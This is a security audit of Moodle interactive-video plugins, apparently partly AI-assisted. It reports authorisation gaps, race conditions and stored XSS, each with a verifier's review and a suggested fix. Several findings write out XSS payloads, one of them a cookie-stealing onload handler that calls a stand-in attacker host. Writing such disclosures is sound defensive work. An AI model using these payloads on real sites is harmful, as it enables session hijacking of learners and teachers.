Separately noted while reading (NOT part of this finding, but far more severe and in the same plugin): ivvideotrack/ajax.php has require_sesskey()+require_login() and then NO capability check and NO context derivation on any of its seven actions. `save_log` (:139-145) takes `logdata` PARAM_RAW, json_decodes it and passes it straight to $DB->update_record('interactivevideo_log', $log) — any authenticated user can overwrite any row of interactivevideo_log site-wide, including other users' stored answers. `update_progress` (:155-185) writes interactivevideo_completion.completiondetails keyed on caller-supplied cmid+userid with no ownership check and without taking get_completion_lock(). `get_completiondetails` (:146-154) and `get_log` (:114-138) read/create rows for arbitrary cmid+userid. `update_advanced_report` (:71-113) writes text1 of an arbitrary log id. These are critical and warrant their own findings.

</details>

---

## MEDIUM

### [local_ivanalytics] The completion write holds no completion lock and leaves the user-progress cache stale

**Where:** `ivanalytics/classes/external/save_progress.php:78-133 (read at 78-81, write at 124-127)`  
**Verification verdict:** CONFIRMED (high confidence)

Lines 78-133 are a read-modify-write over interactivevideo_completion.completiondetails: get_field at :78-81, decode and rebuild at :92-122, set_field at :124-127. interactivevideo_util::get_completion_lock() is never called — the string does not appear anywhere in this plugin — even though the domain rule is that every writer of interactivevideo_completion holds it, and the mod's own equivalent does (locallib.php:618-621, which additionally throws locktimeout rather than proceeding unlocked). The write also uses $DB->set_field directly instead of going through interactivevideo_util::set_userprogress_cache() (locallib.php:217-228), which every locked writer in the mod calls after its update (locallib.php:740, :2053, :2205).

**How it fails:** No special privilege needed — this fires on the ordinary learner playback path, because saveProgress() in amd/src/main.js:306-359 is called on every changed second, on pause (:445-447) and on beforeunload (:461-467). A learner watching a video while completing an interaction has two concurrent requests reading the same completiondetails array: the mod's locked save_progress (locallib.php:618) and this unlocked one. The unlocked writer read its copy before the mod's transaction committed, so its set_field at :124 puts back an array missing the interaction the learner just completed — the learner's XP and completion for that item silently disappear, and the mod's lock cannot prevent it because the other party never takes it. Separately, because the write bypasses set_userprogress_cache(), the MUC user-progress entry keeps serving the pre-write completiondetails for the rest of its TTL, so the watched-percentage the learner sees reverts on the next page load and the custom completion rule in classes/ivcompletion.php:85-93 (which reads the table directly) and the on-screen state disagree.

**Suggested fix:** Wrap the read-modify-write in $lock = interactivevideo_util::get_completion_lock($cm->instance, $userid), throw on failure, release in a finally, and replace the set_field with a full record update followed by interactivevideo_util::set_userprogress_cache($record) — matching locallib.php:618-745.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivanalytics/classes/external/save_progress.php performs an unlocked read-modify-write of interactivevideo_completion.completiondetails (get_field :78-81, rebuild :92-122, set_field :124-127) and never refreshes the mod's user-progress MUC cache. interactivevideo_util::get_completion_lock() and set_userprogress_cache() appear nowhere in the plugin (grep over the whole repo returns nothing), while every mod-side writer of that row takes the lock and updates the cache (locallib.php:618/740 save_progress, :2026/2053 delete_completion_data, :2109/2205 override_completion_xp; the reader at :448-453 populates the cache under the same lock). Reachable by any authenticated user through local_ivanalytics_save_progress (db/services.php:38-44, type write, ajax true, also exposed to MOODLE_OFFICIAL_MOBILE_SERVICE); it is on the ordinary learner path, fired on every newly watched second (amd/src/main.js:442 -> :361 -> :377), on pause (:445-447) and on beforeunload (:461-467), with updatepercentage set whenever the historical percentage moved (:313).

Two corrections to the exploitation narrative:

1. The collision partner is NOT the same learner's own second request. Neither mod/interactivevideo/ajax.php nor this WS calls \core\session\manager::write_close(), so under a locking session handler (Moodle's default for both the file and the redis handler, which this fleet uses) two requests from one browser session serialise at bootstrap and cannot interleave. The realistic concurrent writers are ones in a different session or process: a teacher running override_completion_xp() (locallib.php:2089-2204) or delete_completion_data() (:2017-2053) on that learner while the learner is watching, or the same learner from a second session (mobile-app token session plus the browser — the function is published to the mobile service, or a second device). Those mod-side writers take the lock, do a whole-row read-modify-write of completiondetails, and are defeated by this unlocked writer, which writes back a completiondetails array it read before their commit: the XP override or the "deleted" marker is silently erased, and record.xp (which the analytics writer never recomputes) then disagrees with the details it was summed from.

2. "The watched-percentage the learner sees reverts on the next page load" is wrong. historicalPercentage is rebuilt client-side from interactivevideo_log.text3 fetched via local_ivanalytics_get_last (main.js:100-144), a row this plugin writes directly (:66/:70) and which is not cached. What the stale cache actually affects is the completion record served by mod ajax.php:190 get_progress, which returns the MUC entry (locallib.php:437-442, definition db/caches.php 'userprogress', ttl 3600) — so the per-item completiondetails/reportView and XP shown from that record can lag by up to an hour, while classes/ivcompletion.php:85-93 reads the same column straight from the database and sees the newer value. The two disagree; the mod's own locked writers do not read through the cache (get_or_create_completion, locallib.php:478-483, goes to $DB), so there is no deterministic destruction of the analytics write, only a stale read window.

**Severity:** keep medium

Verified by reading: local_ivanalytics/classes/external/save_progress.php in full; db/services.php:38-44; the plugin's only JS, recovered from amd/build/main.min.js.map (no amd/src is shipped) — call sites at 306-359, 377, 442, 445-447, 461-467 and the historical-percentage derivation at 100-144 all match the cited line numbers; classes/ivcompletion.php:67-109; mod locallib.php 191-228 (cache helpers), 310-324 (get_completion_lock, whose docblock states every writer must hold it), 413-460 (get_progress, cache-first), 478-525, 600-760 (locked save_progress), 2017-2071, 2089-2219; mod db/caches.php (userprogress, ttl 3600); mod ajax.php:179-192.

Grep for get_completion_lock/set_userprogress_cache across the whole ivanalytics repo returns zero hits, so the "never called" half of the claim is exact.

Out of scope for this finding but visible in the same function and worth raising separately: execute() calls only require_login() (:59) — no validate_context(), no capability check, and no check that $record['userid'] is the caller or that $record['cmid'] belongs to a course the caller can reach. $record comes wholly from the caller's JSON (:61) and is passed to insert_record/update_record on interactivevideo_log (:66/:70) and to set_field on interactivevideo_completion keyed by the caller's own cmid+userid (:124-127). That is an unauthenticated-in-effect cross-user, cross-course write for any authenticated user, and it also turns the lost-update above from an accident into something an attacker can drive deliberately.

</details>

---

### [local_ivanalytics] classes/form.php inherits base_form's caller-supplied-context authorisation

**Where:** `ivanalytics/classes/form.php:26 (class declaration); inherited behaviour at mod classes/form/base_form.php:35-45, 64-69, 163-176`  
**Verification verdict:** CONFIRMED (high confidence)

local_ivanalytics\form extends \mod_interactivevideo\form\base_form and overrides only set_data_for_dynamic_submission(), definition(), pre_processing_data() and validation() — it does not override get_context_for_dynamic_submission() or check_access_for_dynamic_submission(). The inherited pair reads contextid from the request (base_form.php:36) and checks mod/interactivevideo:addinstance against whatever context that names (:44), while the write target is assembled from separate request values: id, contextid, courseid, cmid and annotationid are all optional_param at base_form.php:64-69, and process_dynamic_submission() inserts or updates interactivevideo_items on them at :171/:175. This is the authorisation defect the mod's own notes list as open item 1; ivanalytics is one of the fourteen content types that inherit it. On the submit leg core does not resend the JS args, so every one of those values arrives as an editable hidden input.

**How it fails:** A teacher who legitimately holds mod/interactivevideo:addinstance in course A opens the analytics interaction form there, then edits the submitted hidden inputs: keep contextid pointing at the course A module context so check_access_for_dynamic_submission() passes, and set annotationid, cmid, courseid (and id, to target an existing row) to an interactive video in course B. process_dynamic_submission() writes the analytics item into course B's activity — creating one, or updating an existing one to change its xp, hascompletion, completiontracking, char1/char2 thresholds and the intg3/text1 speed-and-seek locks for every learner in a course the teacher has no role in. The capability check passed and the write went somewhere the capability never covered.

**Suggested fix:** Override get_context_for_dynamic_submission() in base_form so the context is derived from the object — resolve the item id through interactivevideo_util::resolve_item_context(), or a new record's annotationid through resolve_instance_context() — and force courseid/cmid/annotationid/contextid onto the record from that resolved module before the insert or update, the way the mod's four repaired dynamic forms now do. Because base_form is the shared parent, verify the change against all fourteen local_iv* content types; tests/dynamic_form_context_test.php in the mod shows the proof shape.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Claim stands as written; two refinements. (1) Scope/attribution: local_ivanalytics contributes no code to this defect — it lives entirely in mod_interactivevideo classes/form/base_form.php (already tracked as open item 1 in the mod's notes) and reproduces verbatim in the other thirteen content types extending it. It should be counted once against the mod with the content types listed as affected, not once per content type. (2) The impact is understated: because process_dynamic_submission() passes the whole POST-derived object to update_record(), the `type` column travels with it, so targeting an existing item id in another course can convert an interaction of any other content type into an analytics one, not merely retune the analytics fields listed.

**Severity:** none — medium is correct; mod/interactivevideo:addinstance is an editing-teacher capability, not a common one, so this is "real capability, wrongly scoped" rather than the :view-level cross-course write that would make it high

Every link verified against the code.

INHERITANCE: ivanalytics/classes/form.php:26 declares `class form extends \mod_interactivevideo\form\base_form`. A grep across the entire plugin returns ZERO matches for `get_context_for_dynamic_submission` or `check_access_for_dynamic_submission` — both inherited unmodified, exactly as claimed. The plugin overrides only set_data_for_dynamic_submission(), definition(), pre_processing_data() and validation().

INHERITED DEFECT (line numbers in the claim are exact):
- base_form.php:35-38 — get_context_for_dynamic_submission() reads `contextid` via optional_param and returns \context::instance_by_id($contextid, MUST_EXIST).
- base_form.php:43-45 — check_access_for_dynamic_submission() requires mod/interactivevideo:addinstance against exactly that caller-named context.
- base_form.php:64-69 — id, contextid, courseid, cmid, annotationid each read as independent optional_param.
- base_form.php:163-176 — process_dynamic_submission() takes get_data(), then update_record('interactivevideo_items', $fromform) at :171 when id > 0, else insert_record at :175. Nothing between the capability check and the write re-derives the target from the object.
- standard_elements() declares contextid, type, id, courseid, cmid, annotationid as hidden form elements, so on the submit leg all arrive as editable POST fields inside get_data(). local_ivanalytics\form::definition() calls standard_elements(false) at form.php:46, so all are present for this form.

REACHABILITY: classes/main.php:37 registers 'form' => 'local_ivanalytics\\form'; mod amd/src/type/base.js:527-528 instantiates it as `new ModalForm({formClass: self.prop.form})`.

CORE DOES NOT SAVE IT: moodle-502/public/lib/form/classes/dynamic_form.php:68-70 only calls external_api::validate_context() and check_access_for_dynamic_submission() on the context THE FORM ITSELF returned; external/dynamic_form.php:64-75 validates only that the class is a dynamic_form subclass before invoking process_dynamic_submission(). No independent constraint on the write target.

WRITE TARGET IS GENUINELY CROSS-COURSE: db/install.xml gives interactivevideo_items its own courseid, cmid, annotationid and contextid columns plus every field named in the claim (xp, hascompletion, completiontracking, char1, char2, intg3, text1), none recomputed server-side.

REFUTATION ATTEMPTS THAT FAILED: (a) the extra non-column properties (timestampassist, requiremintimeview, buttonar) do not break update_record — the DML layer drops properties absent from get_columns(); (b) is_validated() enforces only local_ivanalytics\form::validation()'s char1/char2-vs-completiontracking pairing, which an attacker satisfies trivially; (c) classes/ivmform.php is an unrelated plain class, not an alternate parent.

</details>

---

### [local_ivanalytics] No external function calls validate_context, and a writing function is declared type read

**Where:** `ivanalytics/db/services.php:30-59`  
**Verification verdict:** CONFIRMED (high confidence)

All four functions are registered with 'ajax' => true and 'services' => [MOODLE_OFFICIAL_MOBILE_SERVICE], and none of the four implementations calls \core_external\external_api::validate_context() — so step 3 of the standard external-function checklist is missing everywhere and $PAGE never gets a context set. Separately, local_ivanalytics_add (:31-37) is declared 'type' => 'read' while its execute() performs an insert_record into interactivevideo_items (add.php:79).

**How it fails:** The MOODLE_OFFICIAL_MOBILE_SERVICE registration means the four functions are callable with any user's mobile web-service token, outside the browser session and with no sesskey, which widens every finding above from 'any user with a session' to 'anyone holding any user's token'. The mis-declared type on add means the insert is treated as a read: it stays callable when the site is in read-only maintenance and is not counted as a write by anything that distinguishes them.

**Suggested fix:** Add validate_context($modulecontext) to each execute() after resolving the module, and change local_ivanalytics_add to 'type' => 'write'. Drop MOODLE_OFFICIAL_MOBILE_SERVICE from any function the mobile app does not actually call.

<details><summary>Independent verification</summary>

**Correction from the verifier:** The primary claim holds exactly as stated: db/services.php:30-59 registers all four functions with 'ajax' => true and 'services' => [MOODLE_OFFICIAL_MOBILE_SERVICE], and none of add.php, save_progress.php, get_all.php, get_last.php calls \core_external\external_api::validate_context() or any require_capability() — each performs only validate_parameters() plus a bare require_login() (add.php:55-59, save_progress.php:55-59, get_all.php:57-61, get_last.php:57-61). The consequence that $PAGE carries no context is verified: external_api::call_external_function() replaces $PAGE with a fresh moodle_page (lib/external/classes/external_api.php:181-215) and validate_context() is the only thing that sets the context (:519-522). The mobile-service half of the exploitation is verified too: external_api.php:215-224 applies require_sesskey() only when !WS_SERVER, so a token-authenticated call (mobile service enabled) reaches execute() with no sesskey and no browser session. local_ivanalytics_add is indeed declared 'type' => 'read' (services.php:34) while its execute() inserts into interactivevideo_items (add.php:79) with courseid taken from the caller's JSON (add.php:62).

The impact attributed to the mis-declared type is wrong and should be dropped. Grepping lib/ and webservice/ on MOODLE_501_STABLE, the WS 'type' value is only assigned onto the function descriptor (lib/external/classes/external_api.php:143-144), stored in {external_functions}, and printed in the WS documentation/admin pages — nothing in the dispatch path, session handling, or DML branches on it. Moodle has no read-only maintenance mode gated by WS type, and read/write replica routing in moodle_database is decided per SQL statement (SQL_QUERY_SELECT / SQL_QUERY_AUX_READONLY), not by the function's declared type. So the correct statement is: the declaration is factually wrong and misleads clients (notably the Moodle app, which uses type for its own caching/offline handling) and anyone auditing the service list, but it grants no runtime bypass. Suggested rewrite of the exploitation sentence: "the mis-declared type makes an insert appear as a read in the WS function list and to clients that distinguish them; it does not itself relax any server-side check."

**Severity:** Keep medium only if this finding is read as "these four functions perform no authorisation at all beyond require_login, and the mobile-service registration makes that reachable by token". If the sibling findings already carry the concrete cross-user/cross-course reads and writes (get_all/get_last taking caller-supplied userid+cmid+contextid; add.php:62,79 inserting into a caller-chosen courseid; save_progress writing interactivevideo_completion by caller-supplied cmid/userid), then this entry is the checklist/hardening residue of those and is low on its own — the exploitable consequence is not additive.

Verified against ivanalytics and the m501 core checkout (moodle 5.1 core/public).

Guards checked and found absent: no 'loginrequired' => false (irrelevant here, default true), no 'capabilities' key, no db/mobile.php in the plugin (irrelevant — service registration alone makes the function token-callable), no capability check inside the callee interactivevideo_util::get_logs_by_userids() (locallib.php:1393-1426, which only binds ids safely and formats text against the caller-supplied contextid). So nothing downstream compensates for the missing validate_context.

Two caveats worth carrying into the report: (1) the token path requires the site to have webservices + the official mobile service enabled, which is common but not universal — through the browser AJAX endpoint core still enforces login + sesskey (external_api.php:215-224), so the widening is conditional on that site setting; (2) the missing validate_context() also has a functional side effect worth one line: get_all() reaches format_text via process_text with no $PAGE context, which is the usual source of "$PAGE->context was not set" debugging output.

Also noted while reading, outside this finding's scope but relevant to whoever fixes it: save_progress.php:124-127 writes interactivevideo_completion.completiondetails via set_field keyed on caller-supplied cmid+userid without taking interactivevideo_util::get_completion_lock(), and save_progress.php:139 resolves the cm with get_coursemodule_from_instance('interactivevideo', $record['cmid']) — consistent with the instance-id convention, but the $course object at :137-138 is fabricated from the caller's courseid rather than loaded, so completion_info runs against an unvalidated course id.

</details>

---

### [local_ivaudiotrack] Stored XSS: track url and id are interpolated unescaped into HTML attributes, one of them unquoted

**Where:** `ivaudiotrack/amd/build/main.min.js.map (../src/main.js; amd/src is not shipped):204, 206, 209, 211, 214`  
**Verification verdict:** CONFIRMED (high confidence)

init() builds player markup with template literals and injects it with jQuery .append() at :220-221. item.url reaches a double-quoted src attribute at :206 and :211, item.id reaches a double-quoted id attribute at :204 and :209, and at :214 item.id reaches data-lang=${item.id} with NO surrounding quotes at all, so a single space is enough to start a new attribute. All three values come from interactivevideo_items.content, which classes/main.php:56-77 passes through untouched - only item.name is sanitised, via format_string() into the separate formattedlabel property (:71), and formattedlabel is the one value at :215 that is safe. The content column is written from the form's hidden 'content' element declared PARAM_RAW at classes/form.php:98, so its contents are whatever the submitter posts, not whatever the editor JS built.

**How it fails:** Caller: anyone who can save an audio-track interaction, i.e. mod/interactivevideo:addinstance. Payload: submit the interaction with content = [{"id":"1 onmouseover=alert(document.cookie)","name":"x","url":"a.wav","lang":"en"}] (unquoted-attribute break-out at :214), or url = "a.wav\"></source></video><img src=x onerror=...>" for the quoted-attribute case at :206. Result: the script runs in the browser of every learner who plays that video, because init() runs on the learner playback path and the payload is fetched through the getcontent fragment. On its own this is a teacher injecting into their own course, which mod/interactivevideo:addinstance already carries RISK_XSS for; chained with the cross-course row overwrite above it becomes script execution in a course the attacker holds no role in, which the RISK_XSS grant does not cover.

**Suggested fix:** Escape both values before interpolation. For the id, wrap the attribute in quotes and emit an encoded value; for the url, validate it server-side - main::get_content() should run each entry's url through clean_param($url, PARAM_URL) and drop entries that fail, the same way the mod now treats posterimage - and additionally escape it client-side. Building the <audio>/<video> nodes with document.createElement and element.setAttribute rather than string concatenation removes the class of bug outright.

<details><summary>Independent verification</summary>

**Severity:** none — medium is correct

CONFIRMED in full; every cited line and every intermediate guard checked.

Sinks (source extracted from amd/build/main.min.js.map, sources=["../src/main.js"]; amd/src is genuinely not shipped, only amd/build/main.min.js + .map exist):
- main.js:204 `<video id="audiotrack-${item.id}" class="audiotrack ..." preload="auto"` (double-quoted attr)
- main.js:206 `<source src="${item.url}" type="video/mp4">` (double-quoted attr)
- main.js:209 `<audio id="audiotrack-${item.id}" ...>` (double-quoted attr)
- main.js:211 `<source src="${item.url}" type="audio/${item.url.includes('.wav') ? 'wav' : 'x-m4a'}">` (double-quoted attr; item.url appears twice on this line)
- main.js:214 `<a class="dropdown-item text-white changeaudio px-3" data-lang=${item.id} href="#">` — UNQUOTED attribute value, exactly as claimed; a single space starts a new attribute.
Injection: main.js:220 `$('#annotation-canvas').append(audioHTML)` and :221 `$('#changetrack .dropdown-menu').append(dropdownHTML)`. jQuery .append() HTML-parses, so an `<img src=x onerror=...>` or a broken-out event-handler attribute executes.

Provenance: classes/main.php:56-77 get_content() runs file_rewrite_pluginfile_urls() on the raw string, json_decode()s it, and adds ONLY `formattedlabel = format_string($file->name)` at :71. id, url and lang are returned untouched; formattedlabel is the sole value used in a text position (:215). classes/form.php:94-98 declares `content` as a hidden element with setType(..., PARAM_RAW), and \mod_interactivevideo\form\base_form::process_dynamic_submission() (classes/form/base_form.php:161-176) writes it to interactivevideo_items with no cleaning. The editor-side updateContent() (main.js:323-348) is not a guard — it only fills the hidden input the submitter can overwrite.

Learner reachability: amd/src/viewannotation.js:615 `await ctRenderer[contentType.name].init()` runs every content type's init() on the playback path. init() at main.js:41 calls this.render(audiotrack, 'json') -> amd/src/type/base.js:267 -> displaycontent.js:38 renderContent() -> Fragment.loadFragment('mod_interactivevideo','getcontent') -> lib.php:1336 interactivevideo_output_fragment_getcontent(), which requires only mod/interactivevideo:view (lib.php:1349) and dispatches by row type to main::get_content() at :1377. The hardened fragment rebuilds $arg from the DB row, which is exactly why the stored content column reaches the browser verbatim.

Gate: local_ivaudiotrack\form does not override check_access_for_dynamic_submission(), so base_form:43 requires mod/interactivevideo:addinstance, declared with riskbitmask RISK_XSS at mod db/access.php:31-32 (manager + editingteacher). This matches the finding's own caveat and supports medium rather than high.

Two precision notes, not corrections: (1) item.lang is only compared (main.js:58), never interpolated, so it is not a sink — the finding does not claim otherwise; (2) the escalation sentence ("chained with the cross-course row overwrite above") depends on that separate finding standing on its own, but the claim as stated does not rest on it.

Fix shape: quote data-lang at :214 and escape id/url before interpolation (or build the nodes with DOM APIs / a Mustache template); optionally validate url server-side in main::get_content() with clean_param(..., PARAM_URL) as the mod already does for poster images.

</details>

---

### [local_ivaudiotrack] Both dynamic forms gate on mod/interactivevideo:addinstance (CONTEXT_COURSE) instead of mod/interactivevideo:edit (CONTEXT_MODULE), bypassing module-level edit overrides

**Where:** `ivaudiotrack/classes/upload.php:43-45 (and the inherited check reached from classes/form.php via base_form.php:43-45)`  
**Verification verdict:** CONFIRMED (high confidence)

classes/upload.php:44 does require_capability('mod/interactivevideo:addinstance', $this->get_context_for_dynamic_submission()). mod_interactivevideo/db/access.php:31-40 declares addinstance at contextlevel CONTEXT_COURSE, cloned from moodle/course:manageactivities; db/access.php:41-49 declares mod/interactivevideo:edit at CONTEXT_MODULE, and that is the capability the module itself uses to decide who may edit interactions (lib.php:566 gates the Interactions tab on it, and lib.php:1365 gates fragment editmode on it). Checking the course-level create capability in place of the module-level edit capability means a role override that prohibits or prevents mod/interactivevideo:edit on one activity has no effect on this plugin's editing path, because addinstance is still inherited from the course context into that module context. The plugin ships no db/access.php of its own, so it defines no capability to check instead.

**How it fails:** Caller: an editing teacher in a course where an admin has overridden mod/interactivevideo:edit to Prevent or Prohibit on a specific interactive video - the supported way to lock an activity's interactions while leaving the teacher able to build elsewhere. Payload: open that activity's audio-track interaction editor and save normally; the only capability consulted is addinstance, which the override did not touch. Result: the teacher edits and saves interactions on an activity they were explicitly denied edit rights on, and can upload files through classes/upload.php against the same context.

**Suggested fix:** Check mod/interactivevideo:edit against the module context resolved from the object being edited (and addinstance only on the genuine create path, against the course context resolved from a validated courseid). Since classes/upload.php writes nothing, its check should be mod/interactivevideo:edit on the module context derived from the interaction the modal was opened from, not on a posted contextid.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Both of local_ivaudiotrack's dynamic forms gate on mod/interactivevideo:addinstance (declared CONTEXT_COURSE) instead of mod/interactivevideo:edit (declared CONTEXT_MODULE, and the capability the module itself uses as its authoring gate), so a module-level override of :edit does not constrain them. The exploitable half is classes/form.php only: it inherits the check from base_form.php:43-45 and its process_dynamic_submission() at :63-76 deletes files in the submitted contextid and runs update_record('interactivevideo_items', $fromform) on the submitted id, so a teacher denied :edit on one activity can still update that activity's interactions by calling core_form_dynamic_form directly. classes/upload.php:44 carries the same wrongly-scoped check but has NO impact: process_dynamic_submission() at :97-101 ignores the submitted context and reads the draft area from context_user::instance($USER->id), writing nothing and returning only a draftfile URL for the caller's own file. Drop the "can upload files against the same context" clause; upload.php is hardening/consistency only.

**Severity:** Keep medium, but at the low end of it. It fits the rubric's medium ("requires a real capability but is scoped wrongly") and the bypass is only reachable under a non-default module-level override of mod/interactivevideo:edit; with stock archetypes both capabilities grant to manager+editingteacher identically, so default installs see no divergence. Note the same two lines carry a strictly worse, separately-tracked defect (caller-supplied context as authority) which is where the real severity of this file sits.

VERIFIED AGAINST CODE.

Cited lines exact:
- ivaudiotrack/classes/upload.php:43-45 is require_capability('mod/interactivevideo:addinstance', $this->get_context_for_dynamic_submission()); :35-38 resolves that context from optional_param('contextid').
- classes/form.php:26 extends \mod_interactivevideo\form\base_form and does not override check_access_for_dynamic_submission(), so it inherits base_form.php:43-45 (same capability, same caller-supplied context). These are the plugin's only two dynamic_form subclasses; classes/main.php extends \ivplugin_richtext\main and is not a form. upload.php:44 is the plugin's only capability check anywhere (grepped require_capability/has_capability/require_login/require_sesskey across the whole repo).
- mod db/access.php:31-40 = addinstance, CONTEXT_COURSE, clonepermissionsfrom moodle/course:manageactivities; :41-49 = edit, CONTEXT_MODULE. Both archetypes manager+editingteacher.
- lib.php:566 gates the Interactions settings-nav node on :edit; lib.php:1365 gates fragment editmode on :edit; interactions.php:56 gates the page on :edit; ~20 further :edit sites in ajax.php. So :edit is unambiguously the module's authoring gate.
- Plugin ships no db/access.php (db/ contains only install.php and uninstall.php), so it defines no capability of its own.

The override-bypass premise checked against core, not assumed:
- core\context\module::get_capabilities() (moodle 5.1 core: lib/classes/context/module.php) selects WHERE contextlevel = CONTEXT_MODULE AND component NOT IN (other mods) AND (not other components' subplugins) OR name IN ($extra), where $extra = subplugin caps + <mod>_get_extra_capabilities(). mod_interactivevideo defines no interactivevideo_get_extra_capabilities() (grep of lib.php and locallib.php returns nothing). Therefore mod/interactivevideo:edit IS offered in a module context's override UI and mod/interactivevideo:addinstance is NOT — a Prevent/Prohibit on :edit at one activity leaves addinstance inherited from the course context intact. The claim's premise holds.

The form is the only gate on the path:
- core_form\dynamic_form::__construct (moodle 5.1 core: lib/form/classes/dynamic_form.php:51-73) does external_api::validate_context(get_context_for_dynamic_submission()) then check_access_for_dynamic_submission(), and nothing else.
- core_form\external\dynamic_form::execute (:53-65) only requires class_exists + is_subclass_of(\core_form\dynamic_form). loginrequired applies, sesskey applies, no capability. So any logged-in user can invoke the form class directly with a chosen contextid, and the only capability consulted is addinstance.

Correction to the exploitation narrative: upload.php does not write against the supplied context. process_dynamic_submission() at :97-101 sets $usercontextid = context_user::instance($USER->id)->id and reads the draft area from THAT, returning make_draftfile_url() for the caller's own file. No cross-object primitive there; the wrongly-scoped check is hardening only. All impact is in classes/form.php:63 (delete_area_files on the submitted contextid) and :76 (update_record on the submitted id).

Additional true consequence not in the original claim, worth carrying forward: the divergence also fails the other way. A role granted mod/interactivevideo:edit at a single module but lacking course-level addinstance — a supported and arguably more common configuration than the denial case — is REFUSED by both forms, so this is a functional break as well as an authorisation one.

Scope note for whoever fixes it: the correct fix is not merely swapping the capability name. Both forms take authority from a caller-supplied contextid while writing an object identified by a separately caller-supplied id, which is the fleet's recurring defect class and is already tracked against mod_interactivevideo classes/form/base_form.php:34-44 in CLAUDE.md (item 1 of the open list). Fixing base_form to derive the module from the item row closes the inherited half of this finding for all fourteen local_iv* content types at once; local_ivaudiotrack's own upload.php:44 still needs the same treatment separately since it does not inherit that method.

</details>

---

### [local_ivcourseactivity] Teacher-authored `additionalparameters` is interpolated unescaped into four HTML attributes rendered in the learner's session

**Where:** `amd/src/utils.js (shipped only inside amd/build/utils.min.js.map sourcesContent):380-381 (iframe src), 397 (anchor href), 241 (anchor href), 129 (anchor href), 513; value set at classes/helper.php:216-224 (PARAM_RAW) and stored at classes/helper.php:269`  
**Verification verdict:** CONFIRMED (high confidence)

`helper::add_embed_settings()` registers `additionalparameters` as `PARAM_RAW` (:224) and `process_advanced_settings()` copies it verbatim into the item's `advanced` JSON (:269). utils.js reads it back at :333 into `data.params` and concatenates it into template literals that are handed to jQuery `.append()`, with no escaping and no `PARAM_URL`/`encodeURIComponent` anywhere: `` `<iframe src="${data.activity.url + data.params}" frameborder="0" …>` `` (:380-381), `` `<a href="${data.activity.url + (data.params ? data.params : '')}" …>` `` (:241, :397), and `` `<a class="btn" href="${data.activity.url + data.params}" …>` `` (:513, appended into the embedded activity's own document).

**How it fails:** Caller: anyone who can edit the interaction — nominally an editing teacher, but by chaining finding 1 that is any user holding `addinstance` in any one course, targeting any course. Set the interaction's Additional parameters field to `x" onload="fetch('//attacker/'+document.cookie)` (or `" onerror="…` for the anchors). `applyContentCa()` runs on the normal playback path (`main.js:40-46 applyContent`), so on every learner who reaches that timestamp jQuery parses the string and the injected attribute executes in the learner's Moodle session on mod/interactivevideo/view.php. The same string is re-rendered for teachers in report view (`main.js:53-55 displayReportView`, `fbmain.js:56-59`).

**Suggested fix:** Escape or, better, structure the value: parse `additionalparameters` as a query string and append it with `URLSearchParams` on a `URL` object, then set `iframe.src` / `a.href` via `setAttribute` on created elements rather than string-building HTML. Validate server-side too — the field should not be `PARAM_RAW`.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Teacher-authored `additionalparameters` (PARAM_RAW at local_ivcourseactivity/classes/helper.php:224, copied verbatim at :269, stored into interactivevideo_items.advanced by classes/form.php:43-48 + :70) is read back client-side at utils.js:270/:333 and concatenated unescaped into four HTML attributes rendered with jQuery `.append()` on the learner playback path (utils.js:129 anchor href, :241 anchor href, :380-381 iframe src, :397 anchor href, :513 anchor href inside the embedded activity's own document). Everything in the original claim is confirmed, with two payload/location refinements: (a) the ES source `amd/src/utils.js` is NOT present in the repository — only `amd/build/utils.min.js` and its `.map`; the cited line numbers are correct against the `sourcesContent` in that map, and the raw concatenation was independently confirmed in the minified file that actually runs; (b) the sample payload `" onerror="` will not fire on the three anchor sites — anchors have no `error` event — the working anchor variants are `" onmouseover="` or `" autofocus onfocus="`, while the iframe site at :380-381 does execute with `" onload="` as stated.

VERIFIED, not refuted. Every guard on the path was read.

Chain confirmed end to end:
1. helper.php:216-223 creates the `additionalparameters` text element; :224 sets PARAM_RAW. Refutation attempt: I checked whether the field is gated on the site-level embed setting — it is not. The `if ($allowembed == 1)` block closes at :199; the additionalparameters group (:214-238) is added unconditionally, so the field is authorable even when embedding is disabled site-wide.
2. helper.php:269 copies it verbatim into the advanced object. No clean_param, no PARAM_URL.
3. classes/form.php:43-48 json_encodes it into `advanced`; :70 writes to interactivevideo_items (update_record / insert_record). Confirmed local_ivcourseactivity\form extends \mod_interactivevideo\form\base_form (form.php:26) and that base_form::process_advanced_settings (base_form.php:187-199) applies no filtering of its own.
4. mod_interactivevideo/locallib.php:94-113 get_items() returns rows untouched except `format_string` on `title` (:110); get_item() at :122-128 likewise. So `advanced` reaches the browser raw — no server-side sanitisation exists to refute the finding.
5. main.js:40-46 applyContent() calls applyContentCa() on the normal learner playback path; :53-55 displayReportView() calls applyContent(annotation, true), so the same string re-renders for the teacher in report view. Confirmed as claimed.
6. utils.js:270 `settings = JSON.parse(annotation.advanced)`; :333 `data.params = settings.additionalparameters || ''`; :334-335 prefix with '&' when not already present — this does not impede attribute break-out, the payload just becomes `&x" onload="...`.
7. Sinks confirmed at all five cited offsets, all reached via jQuery `.append()` / `node.append()`.

Strongest confirmation: the SHIPPED MINIFIED build was checked directly, not just the sourcemap. `grep` over amd/build/utils.min.js returns the raw concatenations —
  iframe src="'.concat(data.activity.url+data.params,'"
  href="'.concat(activityUrl).concat(params||"",'" class="btn btn-primary...
  href="'.concat(data.activity.url+(data.params?data.params:""),'"   (twice)
  btn" href="'.concat(data.activity.url+data.params,'"
and a grep for escapeHtml / encodeURIComponent / textContent in that file returns zero hits. So no escaping helper was applied at build time either.

Path reachability note: the non-embed preview sink (:241, via getPreviewHtml at :221) runs whenever settings.embedactivity != 1, which is the default and also the forced state when the site setting disables embedding (utils.js:338-341 and helper.php:274-278). So the finding is live on a default install, not only on embed-enabled sites — this makes it slightly broader than the write-up implies.

Severity: medium is correct and I confirmed the justification rather than assuming it. mod/interactivevideo:edit declares riskbitmask RISK_XSS (mod db/access.php:41-49, archetypes manager + editingteacher), so an editing teacher scripting their own course is within the capability's declared risk — the same reasoning CLAUDE.md already applies to the startscreen.mustache poster finding. The cross-course escalation depends on the separate "finding 1" (addinstance-anywhere), which was outside this verification's scope; the base claim stands without it.

